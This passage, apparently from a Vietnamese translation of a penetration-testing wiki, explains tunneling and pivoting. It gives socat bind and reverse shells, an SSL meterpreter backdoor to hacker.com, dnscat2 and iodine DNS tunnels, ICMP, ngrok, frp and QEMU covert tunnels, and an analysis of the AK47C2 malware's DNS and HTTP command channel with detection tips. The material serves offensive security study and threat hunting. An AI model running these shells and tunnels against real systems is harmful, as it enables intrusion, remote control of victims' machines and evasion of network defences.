victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ngược

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port qua SOCKS

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter qua SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Bạn có thể đi qua **proxy không cần xác thực** bằng kiểu địa chỉ `PROXY` được tài liệu của socat ghi rõ, bằng cách chạy dòng này thay cho dòng cuối cùng trong bảng điều khiển của máy nạn nhân.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Đường hầm SSL Socat

**Bảng điều khiển /bin/sh**

Tạo chứng chỉ ở cả hai phía: Máy khách và Máy chủ

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Port2Port từ xa

Kết nối cổng SSH cục bộ (22) với cổng 443 trên máy của kẻ tấn công

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink là công cụ kết nối dòng lệnh của PuTTY, có các tùy chọn chuyển tiếp SSH tương tự `ssh`.<sup>[[22]](#references)</sup>

Dùng `-P` viết hoa cho cổng SSH. `-pw` được giữ lại để tương thích nhưng làm lộ mật khẩu trong danh sách tiến trình; nếu có thể, hãy ưu tiên xác thực bằng khóa hoặc dùng `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Vì tệp nhị phân này sẽ được thực thi trên máy nạn nhân và đây là ứng dụng khách SSH, hãy mở dịch vụ SSH và cổng để nhận kết nối ngược; ví dụ sau dùng `-R` để chuyển tiếp một cổng có thể truy cập cục bộ đến máy của kẻ tấn công.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## <span class="translation-source-anchor" id="windows-netsh"></span>netsh của Windows

### Port2Port

Khi tạo hoặc thay đổi các quy tắc `portproxy` tồn tại lâu dài, hãy sử dụng tài khoản có các quyền mà máy chủ yêu cầu. Microsoft tài liệu hóa các lệnh thêm, hiển thị và xóa `v4tov4` được dùng bên dưới.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Triển khai `portproxy` thông qua tác vụ đã lên lịch

Khi có thông tin xác thực quản trị, có thể thực thi Trình lập lịch tác vụ từ xa để cài đặt quy tắc chuyển tiếp gốc mà không cần tải lên một công cụ chuyển tiếp riêng. Ví dụ: [`atexec` của Impacket](../windows-hardening/lateral-movement/atexec.md) có thể khiến một điểm pivot lắng nghe trên TCP/443 và chuyển tiếp kết nối đến dịch vụ SMB nội bộ.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Quy tắc này tồn tại lâu dài, vì vậy hãy liệt kê quy tắc bằng `netsh interface portproxy show v4tov4` và xóa quy tắc rõ ràng sau khi thử nghiệm. Hãy nhớ rằng `portproxy` chỉ thực hiện chuyển tiếp; tường lửa máy chủ cũng phải cho phép cổng đang lắng nghe.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Ngụy trang cổng dựa trên nguồn bằng WinDivert

Khi có quyền quản trị để tải trình điều khiển gói tin, một implant Windows có thể duy trì trình lắng nghe trên một cổng cục bộ cao, đồng thời hiển thị cổng dịch vụ hiện có với một máy điều khiển được chọn. Trong thiết kế WinDivert được mô tả, bộ lọc chiều vào khớp với **cả hai** yếu tố: cổng đích TCP công khai và một địa chỉ IP nguồn được cấu hình; sau đó, bộ lọc đổi đích đến trình lắng nghe cục bộ của cửa hậu và đổi cổng nguồn chiều ra thành cổng dịch vụ công khai. Khác với `netsh portproxy` hoặc một [quy tắc chuyển hướng PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) tổng quát, bộ lọc này để cổng công khai khả dụng cho dịch vụ hợp pháp đối với các địa chỉ nguồn khác.<sup>[[68]](#references)</sup>

Implant kiểm tra các kết nối được chuyển hướng để tìm `0x11223344`; chỉ những phiên khớp mới được chuyển đến bước xử lý lệnh. Nó chuyển tiếp các phiên không khớp đến dịch vụ thực trên `127.0.0.1:<external_port>`, vì vậy một điều kiện kích hoạt không chính xác không nhất thiết làm gián đoạn dịch vụ. Mẫu này cần trình điều khiển, một bộ lắng nghe nội bộ, lọc nguồn, viết lại cổng **hai chiều** và một đường dự phòng hoạt động; chỉ viết lại các gói tin đi vào sẽ không giữ được cổng bên ngoài như mong đợi trong các gói tin phản hồi.<sup>[[68]](#references)</sup>

## SocksOverRDP & Proxifier

Bạn cần có **quyền truy cập RDP vào hệ thống**.\
Tải xuống:

SocksOverRDP sử dụng Kênh ảo động của Remote Desktop để truyền kết nối SOCKS5 qua một phiên RDP hiện có; plugin máy khách lắng nghe tại `127.0.0.1:1080`, trong khi thành phần máy chủ chạy trên mục tiêu RDP.<sup>[[25]](#references)</sup>

1. [Tệp nhị phân SocksOverRDP x64](https://github.com/nccgroup/SocksOverRDP/releases) - Công cụ này sử dụng `Dynamic Virtual Channels` (`DVC`) thuộc tính năng Remote Desktop Service của Windows. DVC chịu trách nhiệm **đường hầm hóa các gói tin qua kết nối RDP**.
2. [Tệp nhị phân Proxifier Portable](https://www.proxifier.com/download/#win-tab)

Trên máy tính khách, tải **`SocksOverRDP-Plugin.dll`** như sau:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Giờ đây, chúng ta có thể **kết nối** với **máy nạn nhân** qua **RDP** bằng **`mstsc.exe`**, và sẽ nhận được một **lời nhắc** cho biết **plugin SocksOverRDP đã được bật** và sẽ **lắng nghe** trên **127.0.0.1:1080**.

**Kết nối** qua **RDP** , sau đó tải lên và thực thi tệp nhị phân `SocksOverRDP-Server.exe` trên máy nạn nhân:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Giờ hãy xác nhận trên máy của bạn (máy tấn công) rằng cổng 1080 đang lắng nghe:

```
netstat -antb | findstr 1080
```

Giờ bạn có thể dùng [**Proxifier**](https://www.proxifier.com/) để chuyển tiếp lưu lượng qua cổng đó.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Săn tìm kênh ảo RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) là một đường hầm kênh ảo RDP khác; tên kênh mặc định của nó là `rdp2tcp`, mặc dù người vận hành có thể chọn tên khác.<sup>[[56]](#references)</sup> Việc tạo và đóng kênh được ghi lại trong `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` dưới dạng mã sự kiện **132** và **148**. Tìm `rdp2tcp` và các tên kênh hiếm/ngẫu nhiên, sau đó so sánh chúng với các kênh dự kiến như `XPSRD`, `cliprdr` và `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Chuyển tiếp proxy cho ứng dụng GUI Windows

Bạn có thể cấu hình ứng dụng GUI Windows truy cập qua proxy bằng [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
Trong **Profile -> Proxy Servers** , hãy thêm địa chỉ IP và cổng của máy chủ SOCKS.\
Trong **Profile -> Proxification Rules** , hãy thêm tên chương trình cần chuyển tiếp qua proxy cùng các kết nối đến những địa chỉ IP bạn muốn chuyển tiếp; quy tắc Proxifier có thể khớp ứng dụng, máy chủ đích và cổng.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Tạo đường hầm qua proxy NTLM

Công cụ đã đề cập trước đó, **Rpivot**, có thể chuyển tiếp lưu lượng qua proxy xác thực bằng NTLM. **OpenVPN** cũng có thể định tuyến qua proxy này khi được cấu hình bằng tệp xác thực và phương thức NTLMv2; đây là cách đi qua proxy, không phải vượt qua xác thực proxy.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm xác thực với các proxy NTLM ở phía thượng nguồn, mở các cổng lắng nghe cục bộ và có thể ánh xạ một cổng đường hầm cục bộ tới dịch vụ đích; sau đó, các máy khách có thể sử dụng cổng cục bộ đó.<sup>[[29]](#references)</sup>\
Ví dụ, cổng chuyển tiếp đó là 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Giờ đây, nếu bạn cấu hình dịch vụ **SSH** trên máy nạn nhân, chẳng hạn, lắng nghe ở cổng 443, bạn có thể kết nối tới dịch vụ đó qua cổng 2222 trên máy tấn công.<sup>[[29]](#references)</sup>\
Bạn cũng có thể dùng **meterpreter** kết nối tới localhost:443 trong khi máy tấn công lắng nghe trên cổng 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) là bộ công cụ proxy ngược .NET của Microsoft. Bạn có thể tìm thấy tại đây: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Đường hầm DNS

### <span class="translation-source-anchor" id="iodine"></span>Iốt

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine tạo đường hầm IPv4 thông qua các truy vấn DNS và sử dụng giao diện TUN; theo hướng dẫn thiết lập, cả hai đầu đều cần có quyền tạo các giao diện này.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Truyền tải qua DNS có chi phí phụ trội cao hơn TCP trực tiếp và thường chậm; bạn có thể tạo kết nối SSH được nén qua đường hầm này bằng cách dùng:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Tải xuống tại đây**](https://github.com/iagox86/dnscat2).

Dnscat2 thiết lập một kênh chỉ huy và điều khiển được mã hóa qua DNS; các lệnh máy chủ và máy khách bên dưới tuân theo cách sử dụng được tài liệu hóa.<sup>[[32]](#references)</sup>

Nếu thay vào đó bạn có bản ghi **truy xuất dữ liệu DNSCat không mã hóa**, hãy xem [Giải mã PCAP DNSCat và khôi phục luồng](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Quy trình pháp y đó có các điều kiện tiên quyết khác với việc thiết lập một đường hầm được mã hóa.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**Trong PowerShell**

Bạn có thể dùng [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) để chạy máy khách dnscat2 trong PowerShell; README của công cụ này mô tả các tham số `Start-Dnscat2` được hiển thị bên dưới.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Chuyển tiếp cổng bằng dnscat**

Lệnh tương tác `listen` của Dnscat2 ánh xạ một trình lắng nghe cục bộ đến máy chủ và cổng từ xa.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Thay đổi DNS của proxychains

Proxychains-ng móc vào các kết nối TCP được liên kết động và không thể truyền UDP hoặc ICMP; việc ủy quyền DNS có thể cấu hình được, vì vậy hãy kiểm tra `proxychains.conf` đã cài đặt và trình trợ giúp phân giải tên thay vì mặc định cho rằng luôn dùng một máy chủ phân giải công khai cố định. Các tập lệnh `proxyresolv` cũ cung cấp `PROXY_DNS_SERVER` để chọn máy chủ phân giải; hãy dùng máy chủ có thể truy cập từ điểm trung chuyển khi cần phân giải tên nội bộ.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Đường hầm bằng Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>C2 tùy chỉnh qua DNS TXT / HTTP JSON (AK47C2)

Tác nhân Storm-2603 đã tạo ra một **C2 hai kênh ("AK47C2")** *chỉ* lạm dụng lưu lượng gửi đi qua **DNS** và **HTTP POST thuần** – hai giao thức hiếm khi bị chặn trên mạng doanh nghiệp.<sup>[[2]](#references)</sup>

1. **Chế độ DNS (AK47DNS)**
   • Tạo SessionID ngẫu nhiên gồm 5 ký tự (ví dụ: `H4T14`).  
   • Thêm tiền tố `1` cho *yêu cầu tác vụ* hoặc `2` cho *kết quả* , rồi nối các trường khác nhau (cờ, SessionID, tên máy tính).  
   • Mỗi trường được **mã hóa XOR bằng khóa ASCII `VHBD@H`**, chuyển thành dạng hex và ghép lại bằng dấu chấm – cuối cùng nối với tên miền do kẻ tấn công kiểm soát:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Các yêu cầu dùng `DnsQuery()` cho bản ghi **TXT** (và dự phòng bằng bản ghi **MG**).  
   • Khi phản hồi vượt quá 0xFF byte, cửa hậu sẽ **chia nhỏ** dữ liệu thành các phần 63 byte và chèn các dấu đánh dấu:
     `s<SessionID>t<TOTAL>p<POS>` để máy chủ C2 có thể sắp xếp lại.

2. **Chế độ HTTP (AK47HTTP)**
   • Tạo một phong bì JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Toàn bộ khối dữ liệu được XOR bằng `VHBD@H` → chuyển thành hex → gửi làm nội dung của yêu cầu **`POST /`** với tiêu đề `Content-Type: text/plain`.
   • Phản hồi sử dụng cùng cách mã hóa và trường `cmd` được thực thi bằng `cmd.exe /c <command> 2>&1`.

Ghi chú cho đội ngũ phòng thủ
• Tìm các **truy vấn TXT** bất thường có nhãn đầu tiên là chuỗi hex dài và luôn kết thúc bằng một tên miền hiếm.  
• Khóa XOR cố định theo sau bởi chuỗi ASCII dạng hex rất dễ phát hiện bằng YARA: `6?56484244?484` (`VHBD@H` ở dạng hex).  
• Với HTTP, hãy cảnh báo về các nội dung POST dạng text/plain chỉ gồm ký tự hex và có độ dài là bội số của hai byte.

{{#note}}
Kênh này giữ mỗi nhãn tên miền con trong giới hạn 63 octet của DNS, nhưng chỉ tuân thủ giao thức không có nghĩa là nó kín đáo; các tên miền hiếm, nhãn hex dài và lượng truy vấn vẫn là những dấu hiệu để phát hiện.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Đường hầm ICMP

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans mô tả một đường hầm IPv4 qua ICMP sử dụng thiết bị TUN và các yêu cầu echo ICMP; việc thiết lập cần có đủ quyền để tạo giao diện mạng.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Tải xuống tại đây**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng truyền các kết nối TCP qua ICMP và sử dụng các tùy chọn `-p`, `-l`, `-r` và `-R` bên dưới lần lượt cho proxy, trình lắng nghe cục bộ, máy chủ đích và cổng đích.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) là một tác nhân giúp đưa các dịch vụ mạng cục bộ lên mạng thông qua đường hầm bảo mật; CLI của công cụ này ghi lại các điểm cuối HTTP, TCP và URL tệp, còn tên máy chủ của điểm cuối được in ra có thể thay đổi tùy theo điểm cuối và tài khoản.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Cài đặt

- Tạo tài khoản: https://ngrok.com/signup
- Tải xuống ứng dụng khách:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Cách sử dụng cơ bản

**Tài liệu:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Tác nhân cũng hỗ trợ các tùy chọn xác thực và TLS khi cần.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Tạo đường hầm TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Công khai tệp qua HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Theo dõi các lệnh gọi HTTP

_Hữu ích cho XSS, SSRF, SSTI ..._\
Theo mặc định, tác nhân độc lập cung cấp giao diện kiểm tra HTTP tại `http://127.0.0.1:4040`; giao diện này dành cho lưu lượng HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Tạo đường hầm cho dịch vụ HTTP nội bộ

Tùy chọn `--host-header=rewrite` viết lại tiêu đề HTTP `Host` gửi đến máy chủ thượng nguồn để khớp với dịch vụ cục bộ.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Ví dụ cấu hình đơn giản cho ngrok.yaml

Ví dụ này sử dụng ngrok Agent Config v2; các đường hầm được đặt tên dùng `proto` và `addr`, và được khởi chạy bằng `ngrok start`.<sup>[[42]](#references)</sup> Mở 3 đường hầm:

- 2 TCP
- 1 HTTP với khả năng cung cấp tệp tĩnh từ /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Đường hầm dành cho nhà phát triển của Microsoft

Microsoft Dev Tunnels có thể công khai một dịch vụ cục bộ chạy trên TCP thông qua hạ tầng chuyển tiếp của Microsoft. CLI máy chủ tạo một đường hầm đi ra, trong khi `devtunnel connect` tái tạo cổng được lưu trữ trên máy khách; theo mặc định, đường hầm yêu cầu xác thực, trừ khi các biện pháp kiểm soát truy cập được chủ động nới lỏng.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Điều này có thể đưa RDP ra ngoài qua `*.devtunnels.ms` mà không cần mở một trình lắng nghe kết nối vào mới ở ranh giới mạng. Nó cũng có thể kết hợp với đường hầm kênh ảo RDP như `rdp2tcp`, biến phiên RDP thành điểm pivot giai đoạn hai cho lưu lượng TCP tùy ý.<sup>[[58]](#references)</sup>

Để săn tìm mối đe dọa, hãy tương quan việc thực thi CLI Dev Tunnels với lưu lượng DNS/TLS đến `*.devtunnels.ms` và các sự kiện kênh ảo RDP bất thường. Đường hầm đã xác thực không mặc nhiên vô hại chỉ vì nó sử dụng một máy chủ chuyển tiếp thuộc Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Đường hầm Cloudflare)

Trình kết nối `cloudflared` của Cloudflare Tunnel thiết lập các kết nối đi; ứng dụng được công bố có thể định tuyến HTTP, HTTPS, TCP, SSH và RDP, trong khi đường hầm nhanh được thiết kế cho việc phát triển HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Lệnh một dòng tạo đường hầm nhanh

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Nguồn gốc SOCKS5 (chế độ cũ)

Cờ cũ `--socks5` cho `cloudflared` biết nguồn gốc cục bộ sử dụng SOCKS5; cờ này không tạo trình lắng nghe SOCKS5 cục bộ. Với đường hầm được quản lý, `originRequest.proxyType: socks` cấu hình xử lý nguồn gốc SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Đường hầm thường trực với DNS

Cấu hình đường hầm được quản lý cục bộ sử dụng các khóa viết thường `tunnel`, `credentials-file` và `url` như minh họa bên dưới.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Khởi chạy trình kết nối:

```bash
cloudflared tunnel run mytunnel
```

Trình kết nối thiết lập các kết nối đi và theo mặc định thương lượng QUIC, với HTTP/2 làm phương án dự phòng; đừng cho rằng mọi triển khai đều sử dụng TCP/443. Chỉ chạy trình kết nối với các quyền cần thiết cho triển khai của bạn.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (Proxy ngược nhanh)

[`frp`](https://github.com/fatedier/frp) là một proxy ngược viết bằng Go, hỗ trợ **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX và XTCP**. XTCP sử dụng kỹ thuật đục lỗ P2P, với khả năng thành công phụ thuộc vào NAT. Kể từ **v0.53.0** , công cụ này có thể hoạt động như một **Cổng đường hầm SSH**, cho phép máy chủ mục tiêu sử dụng ứng dụng khách OpenSSH có sẵn mà không cần tệp nhị phân `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Đường hầm TCP ngược kiểu cổ điển

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Sử dụng cổng SSH mới (không cần tệp nhị phân frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Lệnh trên công bố cổng **8080** của máy nạn nhân dưới dạng **attacker_ip:9000** bằng ứng dụng khách OpenSSH có sẵn, trong khi `frps` cung cấp cổng kết nối.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Kết nối ngược UDP có hỗ trợ STUN

Các yêu cầu Binding STUN được gửi từ socket UDP có thể tiết lộ địa chỉ IP và cổng phản chiếu phía máy chủ; lưu lượng định kỳ giúp duy trì ánh xạ NAT. Máy chủ STUN công khai không phải là máy chủ chuyển tiếp cho các gói điều khiển tùy ý.<sup>[[60]](#references)</sup> Một thiết kế kết nối ngược được phân tích đã giữ nguyên socket UDP để gửi một gói dữ liệu điều khiển ngắn, sau đó sử dụng *một kết nối TCP đi riêng biệt* để tải và thực thi lệnh sau khi nhận được tín hiệu kích hoạt.<sup>[[59]](#references)</sup>

Để nhận gói UDP của bộ điều khiển, thiết kế vẫn cần chia sẻ ánh xạ với bộ điều khiển đó và đáp ứng chính sách lọc của NAT. Cơ chế lọc phụ thuộc vào địa chỉ hoặc cổng có thể chấp nhận phản hồi từ máy chủ STUN nhưng loại bỏ gói tin từ một điểm cuối khác.<sup>[[60]](#references)[[61]](#references)</sup> Đường rendezvous của cửa hậu được phân tích chưa được xác minh, vì vậy chỉ riêng việc nhận phản hồi STUN thành công không chứng minh rằng có thể truy cập kênh điều khiển của nó.<sup>[[59]](#references)</sup> Với một giao thức riêng có cơ chế rendezvous tường minh và phương án dự phòng qua relay, xem [cách vượt NAT của camera PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Đường hầm bí mật dựa trên máy ảo với QEMU

Mạng ở chế độ người dùng của QEMU không yêu cầu quyền root hoặc quyền quản trị viên cho mạng ảo, và `-netdev user,hostfwd=...` chuyển tiếp TCP, UDP, hoặc kết nối UNIX từ máy chủ đến máy khách.<sup>[[51]](#references)</sup> TrustedSec đã ghi nhận một máy ảo QEMU Tiny Core và nỗ lực tạo đường hầm SSH ngược trong một sự cố mà EDR chỉ tập trung vào máy chủ có thể bỏ sót hoạt động bên trong máy khách.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Lệnh nhanh gọn

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```
